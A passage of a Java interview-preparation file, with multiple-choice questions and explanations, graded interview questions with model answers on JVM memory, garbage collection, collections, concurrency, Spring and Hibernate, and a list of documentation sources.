- 4 bytes
- 8 bytes
- 24 bytes
+ 16 bytes
! 12 bytes of header and 4 bytes of value. A `Long` takes 24.
? A pod has a 1 GB limit and no heap setting. How large is the maximum heap?
+ 256 MB
- 1 GB
- 512 MB
- 768 MB
! The default is a quarter of the memory that the JVM sees.
? Exit code 137 and no error in the log. What is most likely?
+ The kernel killed the process over its memory limit
- The JVM threw `OutOfMemoryError`
- A deadlock was detected
- The port was already in use
! 137 = 128 + 9, `SIGKILL`. The JVM had no chance to write anything.
? What happens to references when the heap grows from 31 GB to 34 GB?
- Nothing changes
+ They need 8 bytes instead of 4
- They need 4 bytes instead of 8
- They are moved to metaspace
! Compressed references reach 32 GB with 8-byte alignment.
? What does the cost of a copying young collection depend on?
- The size of Eden
+ The number of objects that survive
- The number of dead objects
- The number of classes
! Dead objects are never touched.
? Two objects refer to each other, and no root reaches them. What happens?
- They leak
- Only the older one is collected
- The JVM throws an error
+ Both are collected
! Java checks reachability and does not count references.
? What is the card table for?
- Counting references to each object
- Storing the age of each object
+ Finding references from old to young objects
- Mapping classes to class loaders
! Without it, each young collection would have to search the whole old generation.
? What is a humongous object in G1?
+ An object of at least half a region
- An object above 1 GB
- Any array
- An object that survived 15 collections
! It gets its own regions directly in the old generation.
? A nightly batch must finish fast, and pauses do not matter. Which collector do you try?
+ Parallel
- ZGC
- Epsilon
- Shenandoah
! It gives the most CPU time to the program and accepts long pauses.
? What does ZGC do when your code loads a reference to a moved object?
- It stops all threads until the move is finished
- It throws an exception and retries
- It returns `null` and logs a warning
+ A load barrier finds the new address and repairs the field
! This lets it move objects while the program runs.
? Heap after full GC: 400, 640, 880, 1120 MB over six hours. What is it?
- Normal young garbage
- A code cache problem
- Fragmentation in metaspace
+ A leak
! What stays after a full collection is still referenced, and it grows steadily.
? In a `ThreadLocal` inside a thread pool, what must you do?
+ Call `remove()` in `finally`
- Make it `volatile`
- Create it again for each request
- Nothing, the pool clears it
! The thread lives on, so the value would stay and be seen by the next request.
? When is a softly referenced object collected?
+ When memory is short
- At the next collection, always
- Never
- As soon as `get()` was called once
! The JVM promises only that it is cleared before an `OutOfMemoryError`.
? `Integer a = 1000, b = 1000;` What does `a == b` give?
- `true`
- A compile error
+ `false`
- A `NullPointerException`
! Only -128 to 127 are guaranteed to be shared. Use `equals`.
? A method assigns a new object to its parameter. What does the caller see?
- The new object
- `null`
- A copy of the new object
+ Nothing, its variable is unchanged
! Java passes a copy of the reference.
? You override `equals` but not `hashCode`. What breaks?
- The class does not compile
- `==` stops working
- Sorting with a `Comparator` fails
+ Equal objects can be stored twice in a `HashSet`
! They usually land in different buckets, so `equals` is never called.
? What does PECS say about `List<? extends Number>`?
- You can add integers and read objects
- You can do both
+ You can read numbers from it but not add any
- You can do neither
! The list might be a list of `Double`, so adding an `Integer` would be wrong.
? What does a `switch` over a sealed interface without `default` give you?
- Faster execution
+ A compile error when a new case is forgotten
- Automatic logging of unknown cases
- A `null` check for each field
! The compiler knows all permitted types.
? A `HashMap` with 16 buckets gets its 13th entry. What happens?
- A bucket becomes a tree
+ The table doubles to 32
- The oldest entry leaves
- Nothing until 17 entries
! The threshold is 16 x 0.75 = 12.
? When does a bucket of a `HashMap` become a tree?
- At 8 entries in the whole map
+ A chain grows beyond 8 nodes and the table has 64 buckets or more
- After each resize
- When the keys are strings
! In a smaller table, the map doubles instead.
? How does `ConcurrentHashMap.put` handle an empty bucket?
+ With one compare-and-swap, no lock
- It locks the whole table
- It locks one of 16 segments
- It copies the table
! Segments were the design up to Java 7. For a filled bucket, it locks the first node.
? Which code counts correctly with several threads?
- `map.put(key, map.get(key) + 1)`
- `if (!map.containsKey(key)) map.put(key, 1)`
- `synchronized (key) { count++; }` with new keys
+ `map.merge(key, 1, Integer::sum)`
! Each method of the map is atomic, but two calls one after the other are not.
? Which structure answers "the last price at or before 14:30"?
- `HashMap` with `get`
- `LinkedHashMap` in access order
+ `TreeMap` with `floorEntry`
- `PriorityQueue` with `peek`
! Only a sorted map can find neighbours of a key.
? Why is inserting in the middle of a `LinkedList` slow?
- It copies all elements
- It sorts the list again
+ It must walk to the position first
- It locks each node
! Changing the links is O(1), but finding the place is O(n) with many cache misses.
? What does `list.stream().filter(...).map(...)` do without a terminal step?
- Only the filter runs
+ Nothing runs
- Everything runs, and the result is lost
- It throws an exception
! Intermediate steps only describe the work.
? Why should an HTTP call not run in a parallel stream?
- Streams do not allow exceptions
+ It blocks threads that the whole process shares
- HTTP needs the main thread
- The results come back in random order
! All parallel streams use the common pool, which is about as large as the number of CPUs.
? Which of these creates a happens-before relation between two threads?
- Reading the same plain field twice
- Calling `Thread.sleep(100)`
+ Unlocking a monitor, then locking the same one
- Using two different locks
! Sleeping gives no promise about visibility.
? What is special about `final` fields of a correctly built object?
- They are stored in metaspace
+ Every thread sees them finished, even without a lock
- They can be changed only by the owner thread
- They make all referenced objects immutable
! The memory model gives this promise when `this` does not escape from the constructor.
? 8 threads count hits very often, the total is read once a minute. What fits best?
+ `LongAdder`
- `volatile long`
- `AtomicLong` with a retry loop
- A `synchronized` counter
! It spreads the writes over several cells and adds them when you read.
? A task in `scheduleAtFixedRate` throws an exception once. What follows?
+ It never runs again
- It is retried at once
- It runs again at the next time
- The whole JVM stops
! And nobody tells you. Catch everything inside the task.
? Since Java 24, a virtual thread that blocks inside `synchronized`
- throws an exception
- becomes a platform thread
- is still pinned as before
+ releases its carrier
! JEP 491 removed this case. Native code can still pin.
? Should virtual threads be put into a pool?
- Yes, with 200 threads
- Yes, as many as CPUs
+ No, create one for each task
- Only for database calls
! They are cheap. To limit access to something, use a semaphore.
? Why is reading a file with `FileInputStream.read()` byte by byte slow?
- Each byte becomes an object
- Java checks each byte for UTF-8
+ Each call goes to the kernel
- The file is opened again each time
! `BufferedInputStream` asks for 8 KB at once.
? What must never happen on a Netty event loop?
+ A blocking call
- Reading from a buffer
- Writing a response
- Creating an object
! All other connections of the same loop would wait.
? `this.save()` inside the same class ignores `@Transactional`. Why?
- `this` is not a Spring keyword
- The method is public
- Transactions work only in controllers
+ The call does not go through the proxy
! Spring adds the behaviour in an object around yours.
? An inner `REQUIRED` method throws, and the outer one catches it. What happens at the commit?
- The outer changes are saved
+ `UnexpectedRollbackException`
- Only the inner changes are saved
- A second transaction starts
! Both share one transaction, which is already marked for rollback.
? What is Hibernate's first-level cache?
- A Redis cluster
+ A map of loaded entities for one transaction
- The buffer pool of the database
- A cache shared by all users
! The same ID gives the same object within one persistence context.
? 200 requests per second each hold a connection for 50 ms. How many are in use on average?
+ 10
- 4
- 50
- 200
! Little's law: 200 x 0.05 = 10. The pool needs some reserve on top.
? In your own `HashMap`, why is the table length a power of two?
- Prime numbers are not allowed in Java
+ The bucket is a cheap `hash & (length - 1)`, and an entry has only two possible places after doubling
- It makes collisions impossible
- The garbage collector needs it
! The mask replaces a division. The price is that only the low bits count, so the hash is spread first.
? `static String f(Object o)` and `static String f(String s)` exist. Which one does `f(null)` call?
- `f(Object)`
+ `f(String)`
- It does not compile
- It throws a `NullPointerException`
! The compiler takes the most specific version that fits. With a third version `f(Integer)`, it would not compile.
? A class has `public boolean equals(Point other)` and no other `equals`. What does `list.contains(p)` use?
- `equals(Point)`
+ `equals(Object)`, which compares references
- `hashCode` only
- `compareTo`
! `equals(Point)` is an overload. Collections call `equals(Object)`. `@Override` would have shown the mistake.
? `urls.stream().map(u -> supplyAsync(() -> get(u))).map(CompletableFuture::join).toList()`. What is wrong?
- `join` throws checked exceptions
- The order of the results is lost
+ The calls run one after another
- Nothing
! A stream takes one element through all steps before the next. Collect the futures into a list first, then join them.
? What does `completeOnTimeout` do with the running task?
- It interrupts the thread
- It starts the task again
+ Nothing: only the future gets a value
- It removes the thread from the pool
! The work goes on. Give the HTTP client or the query its own time limit.
? `record Team(List<String> names) {}` gets an `ArrayList` that the caller changes later. What does the record show?
- The old names
+ The new names
- An `UnsupportedOperationException` at the change
- It does not compile
! A record is only shallowly immutable. Copy in the compact constructor: `names = List.copyOf(names);`

@@qa
? {0-1*} What is the difference between JDK, JRE and JVM?
! The JVM loads bytecode and runs it. The JRE is the JVM plus the standard library. The JDK adds the tools for developers, such as `javac`, `jcmd` and `javap`.

Bytecode is the same for every platform, and the JVM is different for each. That is how one jar runs on Linux and on Windows.
? {0-1*} How do class loaders work?
! A class is loaded at its first use. Loading reads the bytes, linking checks them and gives static fields default values, and initialisation runs the static blocks once.

The app loader first asks its parent, the platform loader, and that one asks the bootstrap loader. So nobody can replace `java.lang.String`. A class is identified by its name and its loader together, which explains odd cast errors in application servers.
? {1-2} `ClassNotFoundException` or `NoClassDefFoundError`?
! The first comes when code asks for a class by name, for example `Class.forName`, and it is not there. The second comes when the JVM itself needs a class that existed at compile time and is missing now.

`NoClassDefFoundError` also appears when the static initialiser of the class failed earlier. Then I search the log for the first `ExceptionInInitializerError`, because it has the cause.
? {1-2} How does the JIT compiler work?
! Methods start in the interpreter. After some 200 calls C1 compiles them quickly and adds counters. After several thousand calls C2 compiles them again with strong optimisation, using what the counters show.

C2 inlines small methods, removes objects that do not escape and bets on common cases. If a bet is wrong, it deoptimises: the method goes back to the interpreter and is compiled again later. That is why Java needs a warm-up.
? {2-3} A new pod is slow for the first minute. What do you do?
! Three things are cold: classes, JIT and caches. I send realistic requests to the pod before the readiness probe says yes, let the balancer raise its traffic slowly, and give it more CPU at the start.

To make the work itself smaller, I use an AOT cache from a training run (Java 24 and later), and check what the application does at the start, such as migrations or loading a cache.
? {2-3} When would you use a GraalVM native image?
! For programs that start often and live shortly: serverless functions and command-line tools. It starts in milliseconds and needs less memory.

The price is a long build, no JIT, and a closed world: reflection and proxies must be known at build time. For a service that runs for weeks, the normal JVM is usually faster and easier to examine.
? {0-1*} What is the difference between stack and heap?
! Each thread has its own stack with one frame per method call. A frame holds local variables, either values or references. It disappears when the method returns.

The heap is shared by all threads and holds the objects. The garbage collector cleans it. A full stack gives `StackOverflowError`, usually from endless recursion. A full heap gives `OutOfMemoryError`.
? {1-2} What does an object cost in memory?
! A header of 12 bytes, or 8 with compact headers, then the fields, rounded up to a multiple of 8. So an `Integer` takes 16 bytes and a `Long` 24.

This adds up. A `HashMap<Long, Long>` with a million entries takes about 88 MB for 16 MB of numbers. For large tables of numbers I use primitive arrays or a primitive map.
? {2-3} Your pod is OOMKilled, but the heap looks fine. Explain.
! The limit is for the whole process. Besides the heap there are metaspace, code cache, thread stacks, direct buffers and the tables of the GC. The kernel kills the process without any Java error, and the exit code is 137.

I start one pod with Native Memory Tracking to see which part grows. Then I limit it, for example with `MaxDirectMemorySize`, and set the heap to about 60% of the limit. A larger heap would make it worse.
? {0-1*} How does garbage collection work in Java?
! The collector starts at the roots: local variables of all threads, static fields and native references. Everything it can reach is alive. The rest is garbage, even if objects refer to each other.

The heap has a young and an old part, because most objects die young. The young part is collected often by copying the few survivors. Objects that survive several collections move to the old part, which is collected rarely.
? {1-2} Describe a minor GC step by step.
! Eden is full, so all threads stop at a safepoint. The GC scans the roots and the dirty cards of the old generation. It copies each live young object to the empty survivor space and raises its age, or promotes it to the old generation. Then Eden and the other survivor space are empty as a whole.

The cost depends on the survivors, not on the garbage.
? {1-2*} What memory leaks are possible in Java?
! An object leaks when a root still reaches it, but nobody needs it. The usual cases are a static map without a limit, listeners that are never removed, `ThreadLocal` values in pooled threads, and queues without a limit.

I see it in the used heap after full collections: it rises steadily. Then I take a heap dump, sort by retained size and follow the path to the GC root.
? {2-3} Compare G1 and ZGC. When do you change?
! G1 splits the heap into regions and collects in short stops, with a goal of 200 ms. It is the default and right for most services. Only up to Java 26, the JVM picks Serial below 2 CPUs or 1,792 MB. ZGC does nearly all work while the program runs, with pauses usually below a millisecond at any heap size.

ZGC needs more CPU and memory. I change when the p99 goal is strict and the GC log proves that pauses are the reason. For a batch job I would take Parallel.
? {2-3} How do you read a GC log?
! First the kind of pause: young, mixed, or full. A full one in G1 is an alarm. Then the numbers `356M->91M(512M) 11.4ms`: before, after, heap size, duration.

From two lines I calculate the allocation rate and the promotion rate. And I compare real time with CPU time. If real is much larger, the threads had no CPU, and the problem is outside Java.
? {1-2*} Strong, soft, weak and phantom references?
! A strong reference keeps the object. A soft one is cleared when memory is short, always before an `OutOfMemoryError`. A weak one is cleared at the next collection when no strong one exists. A phantom one only tells me that the object is gone, for cleaning native memory.

`WeakHashMap` is for extra data about an object. For caches I do not use soft references but a cache with a size limit.
? {1-2} Which kinds of `OutOfMemoryError` do you know?
! `Java heap space`: the heap is full, so I take a heap dump. `Metaspace`: too many classes, often a class loader leak. `Cannot reserve ... direct buffer memory`: buffers outside the heap. `unable to create native thread`: a limit of the operating system, so I count threads.

The thread that gets the error is often innocent. It only asked last.
? {0-1*} What is the difference between `==` and `equals`?
! For primitives, `==` compares values. For objects it compares references: is it the same object? `equals` compares the content, if the class defines it.

The classic trap is `Integer`. Values from -128 to 127 are shared, so `==` works in the test and fails with an ID of 1000.
? {0-1*} Why is `String` immutable?
! It can then be shared between threads and kept in the string pool. The hash code can be stored, which makes it a fast key. And a value that was checked, such as a file name, cannot change after the check.

The price is a new object for each change, so I use a `StringBuilder` in loops.
? {0-1*} What is the string pool?
! A table in the JVM with one copy of each string literal. Two equal literals are the same object. `new String("a")` makes another one, and `intern()` returns the pooled copy.

It lives in the heap, so unused entries can be collected.
? {0-1*} `String`, `StringBuilder` or `StringBuffer`?
! `String` cannot change. `StringBuilder` can, and is the right one for building text in a loop. `StringBuffer` is the same with a lock on each method, which I practically never need.

For one expression such as `"a" + b`, the plus sign is fine. The compiler makes an efficient call out of it.
? {0-1*} Explain the contract between `equals` and `hashCode`.
! Equal objects must have equal hash codes. The other direction is not required.

If I override only `equals`, two equal objects usually land in different buckets, and a `HashSet` stores both. Both methods must use the same fields, and these must not change while the object is a key. A record gives me this for free.
? {0-1} Is Java pass by value or pass by reference?
! Always by value. For objects, the value is the reference. So a method can change the object I gave it, but if it assigns a new object to its parameter, my variable does not notice.
? {0-1*} What is the difference between `final`, `finally` and `finalize`?
! `final` forbids a new assignment, overriding or extending. `finally` is the block after `try` that runs with or without an exception, but not after `System.exit`. `finalize` was a method called before collection. It is deprecated for removal, and I use `try`-with-resources or a `Cleaner`.
? {0-1*} Interface or abstract class?
! An interface says what something can do, and a class can implement many. An abstract class can have fields and constructors, but a class extends only one.

I start with an interface. I take an abstract class only when the subclasses share state. Default methods made interfaces stronger, but they still cannot hold fields.
? {0-1*} Checked or unchecked exceptions?
! The compiler forces me to handle checked ones, such as `IOException`. Unchecked ones extend `RuntimeException` and usually mean a bug or a broken rule.

I use checked ones only when the direct caller can react sensibly. One consequence to know: Spring rolls back only for unchecked ones by default.
? {1-2*} What is type erasure?
! Generics exist only for the compiler. In the bytecode, `List<String>` is a `List`, and the compiler adds casts. So I cannot write `new T()`, and `List<String>` and `List<Integer>` have the same class at run time.

It was done so that old code could go on working with new code.
? {1-2} Explain `extends` and `super` in wildcards.
! `List<Integer>` is not a `List<Number>`, or somebody could add a `Double`. With `List<? extends Number>` I can read numbers, but not add. With `List<? super Integer>` I can add integers, but read only objects.

The rule is PECS: producer extends, consumer super. `Collections.copy` uses both.
? {0-1*} What is a record, and when do you not use it?
! A short class for data. The fields are final, and the compiler writes constructor, accessors, `equals`, `hashCode` and `toString`. I use it for DTOs, map keys and results.

Not for JPA entities, because they need an empty constructor and fields that can change. And a list inside a record can still change, so I copy it in the constructor.
? {1-2} What do sealed types bring?
! They list which classes may implement an interface. A `switch` over them then needs no `default`, and the compiler reports a forgotten case.

I use it for results: `Paid`, `Declined`, `Unknown`. A boolean would have hidden the third case, and there people pay twice.
? {0-1*} How does a `HashMap` work inside?
! It is an array of buckets. The hash code is mixed (`h ^ h >>> 16`), and the lowest bits give the bucket. Entries in the same bucket form a chain and are compared by hash and then `equals`.

When more than 75% of the size is used, the array doubles. Each entry stays or moves by exactly the old length. A long chain becomes a tree at 9 nodes, if the table has 64 buckets or more. So lookups are O(1) normally and O(log n) in the bad case.
? {1-2*} `HashMap` or `ConcurrentHashMap`?
! `HashMap` is for one thread. With several, entries are lost and the size is wrong, without an exception. `ConcurrentHashMap` reads without locks, puts into an empty bucket with one compare-and-swap, and locks only one bucket otherwise.

It does not allow `null`. And two calls in a row are not atomic, so I use `merge` or `computeIfAbsent`.
? {0-1*} `ArrayList` or `LinkedList`?
! Nearly always `ArrayList`. Access by index is O(1), and the memory lies in one piece, which the CPU caches like. `LinkedList` must walk to every position and needs 24 bytes per element instead of 4.

For a queue or a stack I take `ArrayDeque`. I measured inserts in the middle of 100,000 elements: the array was about ten times faster.
? {0-1*} What are fail-fast iterators?
! They notice that the collection was changed during the iteration and throw `ConcurrentModificationException`. They compare a change counter. One thread is enough: removing an element inside a for-each loop does it.

It is only a help and not a guarantee. The right way is `removeIf` or `iterator.remove()`. The concurrent collections do not throw.
? {0-1*} What is the difference between `Comparable` and `Comparator`?
! `Comparable` is inside the class and defines its one natural order with `compareTo`. A `Comparator` is a separate object, so I can have many: by salary, by date.

I write `Comparator.comparingInt(...)`, because `a - b` can overflow. And I keep `compareTo` consistent with `equals`, because a `TreeSet` trusts only `compareTo`.
? {1-2*} `HashMap`, `LinkedHashMap` or `TreeMap`?
! `HashMap` has no order and is fastest. `LinkedHashMap` keeps the order of insertion or of last use, which makes a small LRU cache. `TreeMap` keeps the keys sorted with O(log n), and answers questions about neighbours, such as the next smaller key.
? {1-2*} How do streams work, and what does lazy mean?
! Steps such as `filter` and `map` only build a plan. The last step, such as `collect`, starts it. Then each element goes through the whole chain, and `findFirst` can stop early.

So nothing runs without a terminal step, and a stream can be used only once. `sorted` is an exception: it must see all elements first.
? {1-2} Why are parallel streams dangerous in a web service?
! All of them share the common pool, with about one thread per CPU. If one stream waits for a slow HTTP call, the others wait too, and `CompletableFuture` without an executor as well.

They fit pure calculation over large arrays on a machine with free cores. For calls to other services I use virtual threads or an own pool.
? {1-2*} What does `volatile` guarantee?
! A read sees the latest write of any thread, and everything written before that write is visible as well. It does not make `count++` atomic, because that is a read, an addition and a write.

I use it for a stop flag, or to publish an immutable settings object. Without it, the JIT may read the flag once and loop for ever.
? {1-2*} `synchronized` or `ReentrantLock`?
! `synchronized` is shorter and always releases the lock. `ReentrantLock` can do more: try with a time limit, wait interruptibly, be fair, and have several conditions.

I start with `synchronized`. On Java 21 with virtual threads, I would use `ReentrantLock` around I/O because of pinning. That reason is gone since Java 24.
? {0-1*} What is the difference between `wait` and `sleep`?
! `wait` belongs to every object, needs its lock, and **releases** it while waiting. `notify` wakes it. `sleep` belongs to `Thread`, only passes time, and keeps all locks.

`wait` always stands in a `while` loop that checks the condition again. In new code I use a `BlockingQueue`.
? {0-1*} `Runnable` or `Callable`?
! `Runnable` returns nothing and cannot throw checked exceptions. `Callable` returns a value and can throw. An executor gives me a `Future` for it.

With `submit`, exceptions are stored in the `Future`. If nobody calls `get`, they disappear silently.
? {1-2*} How does `ThreadPoolExecutor` decide what to do with a new task?
! Below the core size, it starts a thread. Then it fills the queue. Only when the queue is full, it adds threads up to the maximum. After that, it rejects.

So with an unlimited queue the maximum never matters. I give the queue a limit, name the threads, and choose what happens when it is full.
? {1-2*} What does `CompletableFuture` do, and where are the traps?
! It is a result that comes later, with steps to run then. `thenApply` transforms a value, `thenCompose` starts the next asynchronous call, `allOf` waits for many.

The traps: without an executor, the work runs in the common pool. A timeout does not stop the running work. And an error is lost if nobody handles it.
? {1-2*} When do virtual threads help?
! When many requests wait at the same time for a database or another service. A waiting virtual thread leaves its carrier and costs only a small stack in the heap. The code stays simple and blocking.

They do not help with calculation. And they remove the limit that the old pool gave, so I put a semaphore in front of the database.
? {2-3} What are structured concurrency and scoped values?
! Structured concurrency ties subtasks to a block. If one fails, the others are cancelled, and nothing runs on after the block. It is a preview up to Java 27 and planned as final for Java 28.

A scoped value, final in Java 25, passes data such as the user down the call tree. It cannot be changed and ends with the block, so it cannot leak like a `ThreadLocal`.
? {2-3} How do you find the cause of a deadlock in production?
! Requests hang, and the CPU is idle. I run `jstack` or `jcmd <pid> Thread.print`. It prints "Found one Java-level deadlock" with both threads, the locks and the lines.

I save the dump and restart. The repair is one order for all locks, or `tryLock` with a time limit. A deadlock between a pool and its own subtasks is not reported, so there I look for many threads waiting at the same `get()`.
? {2-3} CPU is at 100%. Which line of code is it?
! `top -H -p <pid>` shows the busiest threads. If they are GC threads, it is a memory problem. If not, I take a thread dump and look for the same thread ID in `nid=`.

When the load is spread over many threads, I record a minute with JFR or async-profiler and read the flame graph.
? {1-2*} What is dependency injection, and why the constructor?
! The class does not create its helpers. It receives them. So I can give it a mock in a test and another implementation in production. Spring does the connecting.

With the constructor, the object is complete from the first moment, the fields are `final`, and I see when a class needs too many things.
? {1-2} Describe the life of a Spring bean.
! The constructor runs, then other injection points are filled, then `@PostConstruct`. After that, a post-processor may wrap the bean in a proxy, for example for transactions. At the shutdown, `@PreDestroy` runs.

Therefore `@Transactional` has no effect inside `@PostConstruct`. The default scope is singleton, so a bean must not keep data of one request in a field.
? {1-2} Why does `@Transactional` sometimes do nothing?
! Spring puts a proxy around the bean, and only calls through this proxy start a transaction. A call with `this`, a private or final method, or an object made with `new` does not pass it.

I move the method to another bean or use `TransactionTemplate`. And I test it against a real database: an error in the middle must leave nothing behind.
? {2-3} `REQUIRED` against `REQUIRES_NEW`?
! `REQUIRED` joins the running transaction. If the inner part fails, everything is rolled back, even if I catch the exception outside. Then the commit throws `UnexpectedRollbackException`.

`REQUIRES_NEW` pauses the outer one and takes a second connection. That fits an audit entry that must survive. But each thread then holds two connections, and a small pool can block itself.
? {1-2} What is the N+1 problem?
! One query loads a list, and then each element runs another query for something lazy. 50 orders make 51 queries. It is invisible on a laptop and slow in production.

I use a projection with a join, a fetch join or a batch size. `EAGER` is not the cure: it only moves the problem. A test that counts the statements keeps it away.
? {2-3} First-level and second-level cache in Hibernate?
! The first level is the persistence context. It lives for one transaction, always exists, and returns the same object for the same ID. The second level is shared by all transactions, holds only values, and must be switched on.

I use the second level only for data that rarely changes. If another program writes to the same table, it shows old values.
? {2-3} How large should the connection pool be?
! Requests per second times the seconds that each one holds a connection. 300 times 0.02 is 6, so 10 is fine. Then I look at the sum over all pods, because the database works best with few active connections, about twice its cores.

If the pool is empty under load, I first ask who holds the connections. Often it is an HTTP call inside a transaction.
? {2-3} Why is Java deserialisation dangerous?
! The bytes decide which classes are created, and their code runs before my cast. With library classes on the class path, an attacker can build a chain that ends in a command.

I use JSON with fixed classes. Where I cannot remove it, I set a filter with an allow-list for the whole JVM.
? {2-3} Which Java version would you choose for a new service, and why?
! The newest LTS, which is Java 25 today. It has virtual threads without the `synchronized` problem, final scoped values, generational ZGC, and the AOT cache with profiles.

I check that the framework and the drivers support it. For an old service, each step up usually gives less memory and shorter pauses without a change in the code.
? {1-2} Write a `HashMap`. What do you say before you start?
! I fix the rules first: null keys or not, a table with a power of two, chains as linked lists, load factor 0.75, not safe for threads. Then I write `find`, because `get`, `put` and `remove` all need the same search.

The three details that count: spread the hash, keep the hash in the node so that a resize does not call `hashCode` again, and remember `next` before moving a node.
? {1-2} How does the compiler choose between overloaded methods?
! At compile time, from the declared types. First without boxing and varargs, then with boxing, then with varargs. In each round the most specific version wins, and if there is none, it does not compile.

Overriding is different: the real object decides at run time. So `equals(Point)` next to `equals(Object)` is a trap, and `@Override` protects against it.
? {1-2} Why should a constructor not call a method that can be overridden?
! The method of the subclass runs before the fields of the subclass are initialised. It sees null and 0, and values that it sets may be overwritten by the field initialisers afterwards.

I make such methods `private` or `final`, or use a static factory that first builds the object and then calls `init`.
? {1-2} How do you make a class immutable if it has a list and an array?
! A final class with private final fields. I copy the list with `List.copyOf` and the array with `clone` when they come in, and I check the copies. The array is copied again when it goes out.

The elements must be immutable too. A record saves the typing, but not the copies.
? {1-2} What are the four parts of a `Collector`?
! The supplier makes an empty container, the accumulator adds one element, the combiner joins two containers, and the finisher turns the container into the result.

The combiner is used only in parallel streams, so a wrong one stays hidden until somebody writes `parallelStream`. I test a collector of my own both ways.
? {1-2} `long ms = 30 * 24 * 60 * 60 * 1000` is negative. Why?
! All factors are `int`, so the product is an `int` and overflows. The change to `long` comes after that.

I write `30L * ...`, or better `Duration.ofDays(30).toMillis()`. For values from users I use `Math.multiplyExact`, which throws.
? {1-2} Why can `HashSet` and `TreeSet` disagree about duplicates?
! `HashSet` uses `hashCode` and `equals`, `TreeSet` uses `compareTo`. For `BigDecimal`, 2.0 and 2.00 are not equal but compare as 0. So the first set has two elements and the second has one.

In my own classes I keep `compareTo` consistent with `equals`, or I write in the documentation that it is not.
? {2-3} Call five services at once and return what is there after 200 ms.
! One `CompletableFuture` per call on my own executor, or on virtual threads. Each gets `completeOnTimeout` with a value that means "missing", and `exceptionally` for errors. I start all of them, keep them in a list, and only then join.

The time limit of the future does not stop the call. So the HTTP client has the same limit, and I count the missing answers in a metric.
? {2-3} How do you keep a map from a type to its handlers type-safe?
! The key is a `Class<E>`, and the method is `<E> void on(Class<E> type, Consumer<? super E> handler)`. Inside, the value type is not known to the compiler, so there is one cast, `type.cast(event)`, in one place.

The caller never casts. The limit: `Class<List<String>>` does not exist because of erasure. For that I need a type token, as Jackson's `TypeReference` does.
? {2-3} Your fail-fast iterator works in tests. Does it protect against other threads?
! No. The change counter is a normal field, so another thread may not see it, and the check and the read are two steps. It finds mistakes inside one thread, such as removing in a for-each loop.

For several threads I use a `ConcurrentHashMap`, whose iterators never throw but may miss new entries, or I copy the data under a lock.

@@sources
- Java SE support roadmap, Oracle | https://www.oracle.com/java/technologies/java-se-support-roadmap.html
- JDK 27 project page, features and dates | https://openjdk.org/projects/jdk/27/
- The java command, JDK 25 | https://docs.oracle.com/en/java/javase/25/docs/specs/man/java.html
- The jcmd command, JDK 25 | https://docs.oracle.com/en/java/javase/25/docs/specs/man/jcmd.html
- G1 collector, HotSpot tuning guide 25 | https://docs.oracle.com/en/java/javase/25/gctuning/garbage-first-g1-garbage-collector1.html
- G1 tuning, HotSpot tuning guide 25 | https://docs.oracle.com/en/java/javase/25/gctuning/garbage-first-garbage-collector-tuning.html
- Choosing a collector, HotSpot tuning guide 25 | https://docs.oracle.com/en/java/javase/25/gctuning/available-collectors.html
- Memory leaks and OutOfMemoryError, troubleshooting guide 25 | https://docs.oracle.com/en/java/javase/25/troubleshoot/troubleshooting-memory-leaks.html
- JEP 254: Compact strings | https://openjdk.org/jeps/254
- JEP 374: Biased locking disabled | https://openjdk.org/jeps/374
- JEP 439: Generational ZGC | https://openjdk.org/jeps/439
- JEP 377: ZGC for production | https://openjdk.org/jeps/377
- JEP 521: Generational Shenandoah | https://openjdk.org/jeps/521
- JEP 522: G1 with less synchronisation | https://openjdk.org/jeps/522
- JEP 523: G1 as the default everywhere | https://openjdk.org/jeps/523
- JEP 483: AOT class loading and linking | https://openjdk.org/jeps/483
- JEP 515: AOT method profiling | https://openjdk.org/jeps/515
- JEP 450: Compact object headers, the layout | https://openjdk.org/jeps/450
- JEP 534: Compact object headers by default | https://openjdk.org/jeps/534
- JEP 180: Trees in HashMap buckets | https://openjdk.org/jeps/180
- JEP 444: Virtual threads | https://openjdk.org/jeps/444
- JEP 491: No pinning in synchronized | https://openjdk.org/jeps/491
- JEP 506: Scoped values | https://openjdk.org/jeps/506
- JEP 543: Structured concurrency, final in 28 | https://openjdk.org/jeps/543
- JEP 290: Serialisation filters | https://openjdk.org/jeps/290
- Source of HashMap, JDK 25 | https://raw.githubusercontent.com/openjdk/jdk/jdk-25-ga/src/java.base/share/classes/java/util/HashMap.java
- Source of ConcurrentHashMap, JDK 25 | https://raw.githubusercontent.com/openjdk/jdk/jdk-25-ga/src/java.base/share/classes/java/util/concurrent/ConcurrentHashMap.java
- Source of the object header (markWord), JDK 25 | https://raw.githubusercontent.com/openjdk/jdk/jdk-25-ga/src/hotspot/share/oops/markWord.hpp
- Compilation thresholds in HotSpot, JDK 25 | https://raw.githubusercontent.com/openjdk/jdk/jdk-25-ga/src/hotspot/share/compiler/compiler_globals.hpp
- Java Language Specification 25, chapter 17: threads and locks | https://docs.oracle.com/javase/specs/jls/se25/html/jls-17.html
- Virtual threads guide, Oracle | https://docs.oracle.com/en/java/javase/25/core/virtual-threads.html
- ThreadPoolExecutor, API 25 | https://docs.oracle.com/en/java/javase/25/docs/api/java.base/java/util/concurrent/ThreadPoolExecutor.html
- GraalVM Native Image basics | https://www.graalvm.org/latest/reference-manual/native-image/basics/
- Spring: @Transactional and proxies | https://docs.spring.io/spring-framework/reference/data-access/transaction/declarative/annotations.html
- Spring: transaction propagation | https://docs.spring.io/spring-framework/reference/data-access/transaction/declarative/tx-propagation.html
- Spring Boot: all properties and defaults | https://docs.spring.io/spring-boot/appendix/application-properties/index.html
- Spring Boot: graceful shutdown | https://docs.spring.io/spring-boot/reference/web/graceful-shutdown.html
- HikariCP settings | https://raw.githubusercontent.com/brettwooldridge/HikariCP/dev/README.md
- HikariCP: about pool sizing | https://github.com/brettwooldridge/HikariCP/wiki/About-Pool-Sizing
- Hibernate 7 user guide | https://docs.jboss.org/hibernate/orm/7.0/userguide/html_single/Hibernate_User_Guide.html
- Kubernetes: termination of pods | https://kubernetes.io/docs/concepts/workloads/pods/pod-termination/
- Netty user guide | https://netty.io/wiki/user-guide-for-4.x.html
- Apache Log4j security page | https://logging.apache.org/security.html
- JUnit user guide | https://docs.junit.org/current/overview.html
- Java interview questions, GUVI | https://www.guvi.in/blog/java-interview-questions-and-answers/
- Core Java interview questions, Let's Code | https://lets-code.co.in/articles/corejavainterviewquestions
- Java interview handbook, freeCodeCamp | https://www.freecodecamp.org/news/java-interview-prep-handbook/
- Advanced Java interview questions, Apna | https://apna.co/career-central/advanced-java-interview-questions-2026/
